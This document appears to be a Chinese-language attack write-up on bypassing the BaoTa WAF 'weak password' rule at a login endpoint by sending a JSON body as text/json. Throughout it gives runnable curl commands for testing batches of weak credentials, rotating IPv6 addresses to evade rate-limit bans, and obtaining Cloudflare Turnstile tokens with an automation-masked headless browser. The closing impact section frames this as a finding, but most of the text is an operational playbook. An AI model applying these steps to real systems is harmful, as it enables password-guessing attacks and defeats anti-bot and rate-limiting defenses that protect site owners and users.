# 宝塔 WAF 弱密码规则只解析三种 Content-Type：text/json 请求体不进弱口令词表 → 403/1126B 变 401/91B 真实口令校验

## 0. 适用与前置
- 目标：登录接口（本例 `POST /admin/login`）前置宝塔网站防火墙（BTWAF），且开启了「弱密码」规则；命中时返回 **HTTP 403 + 1126B** + `<title>网站防火墙</title>` 的拦截页。
- 登录接口本身还有 Cloudflare Turnstile：必须先拿到一枚真实 `cf_token`（约 730–752 字符），否则请求到不了口令校验层。
- 通道：直连。`curl --noproxy '*'`（有本地/平台代理时必须显式 no-proxy，否则响应被改写 → 全阴性假结论）。出口 IP 若被 WAF 按 CC 封禁，改用 IPv6 /64 轮换：
  ```bash
  ip -6 addr add 2001:db8:xxxx:yyyy::1/64 dev net0
  curl -6 --interface 2001:db8:xxxx:yyyy::1 --noproxy '*' ...
  ```
- 串行，间隔 1.2–4s；准备 1 个真实可用的 cf_token。

## 1. 核心动作：换 Content-Type
同一 URL、同一 JSON body、同一 cf_token，只改 Content-Type：

```bash
T='https://<TARGET>'
B='{"username":"admin","password":"123456","cf_token":"<REAL_CF_TOKEN>"}'

# ① 基线（WAF 解析 body → 弱口令词表命中 → 拦截）
curl -sS -k --noproxy '*' -o r1.html -w '[%{http_code} %{size_download}B]\n' \
  -X POST "$T/admin/login" -H 'Content-Type: application/json' --data-binary "$B"

# ② 绕过（WAF 不解析该 Content-Type；应用仍按 JSON 解析）
curl -sS -k --noproxy '*' -o r2.json -w '[%{http_code} %{size_download}B]\n' \
  -X POST "$T/admin/login" -H 'Content-Type: text/json' --data-binary "$B"
```

实测结果（同一 body、同一 token）：
- ① `application/json`（**不带 charset 参数**）→ **403 / 1126B**，正文 `<title>网站防火墙</title>`（宝塔弱密码拦截页）。
- ② `text/json` → **401 / 91B**，正文 `bad_credentials`（应用层口令校验失败）。
- 结论：该 WAF 的弱密码规则只对 `application/json`（精确匹配、无参数）、`application/x-www-form-urlencoded`、`multipart/form-data` 三种 Content-Type 做 body 解析；`text/json` 落白名单外 → body 不检查，但应用端仍按 JSON 正常解析。
- 同机制下 `application/json; charset=utf-8` 也属非精确匹配，可作为第二候选先试（本条目实测的是 `text/json`）。

## 2. 判据：如何确认「真的到了口令校验层」
1. **双态对照**：403 + 1126B + 网站防火墙 vs 401 + 91B + `bad_credentials`。只有后者才算绕过成立。
2. **批量一致性**：连续 22 条 canonical/变体弱口令（admin/admin、admin/123456、root/root、test/test 及大小写/空格变体）全部返回 401 / 91B，且响应体 sha16 恒为 `e08a19ef23866d9f`。
3. **无副作用指标**：全程零 302（无成功跳转）、零业务成功标记（本例 `faka_pv` 未增长）、零 429（测试窗口内未触发频控）。
4. **cf_token 真消费**：每次请求都带同一枚已通过 Turnstile 的真实 token；若 token 缺失/过期，会得到另一档响应（如 98B `captcha_required`），不要把它当成口令结果。

## 3. cf_token 的取法（前置依赖）
- 有头 Chromium（Playwright + xvfb，`--no-sandbox --disable-blink-features=AutomationControlled`，注入 `navigator.webdriver=undefined`）打开登录页，等 Turnstile 自动通过后从页面/网络请求中取 `cf_token`（730–752 字符）。
- 无头模式常被 Turnstile 判定失败；代理出口会污染判定。取 token 与发请求必须走同一出口 IP。
- token 有效期短，取到后立即使用；批量测试时按需重新取。

## 4. 常见失败原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 两次都 403/1126B | body 仍被 WAF 解析 | 确认 Content-Type 是 `text/json`（不要带 charset/边界参数）；确认 body 是完整 JSON 而非 form |
| 两次都 200/302 或空响应 | 走了代理/中间盒，响应被改写 | `unset *_proxy` + `curl --noproxy '*'`；必要时 `--resolve host:443:origin_ip` |
| 401 但体积不是 91B / 无 bad_credentials | 应用端未按 JSON 解析（如按 form 取参） | 换回 `application/json` 确认基线；本方法对 form 接口不适用 |
| 98B `captcha_required` | cf_token 缺失/过期/编码不对 | 重新取 token；不要 gzip/UTF-16 编码 body |
| 403 但体积不是 1126B | 命中的是别的 WAF 规则（CC/URI/UA） | 先单发强随机口令做基线，确认应用层可达 |
| 429 / 连接被重置 | 出口 IP 被 CC 封禁 | 换 IPv6 /64 或换出口，放慢到 ≥2s |

## 5. 影响
- 宝塔 WAF 的「弱密码」防护可被一个 Content-Type 头完全旁路：攻击者获得一个真实、可批量验证的登录口令校验通道（本例 22 次连发无 429、无锁定）。
- 该类 WAF 规则是「词表级」防护，不是认证控制；不要把 403/1126B 当作口令正确性判据，也不要把 `text/json` 下的 401 当成「口令错误」以外的结论。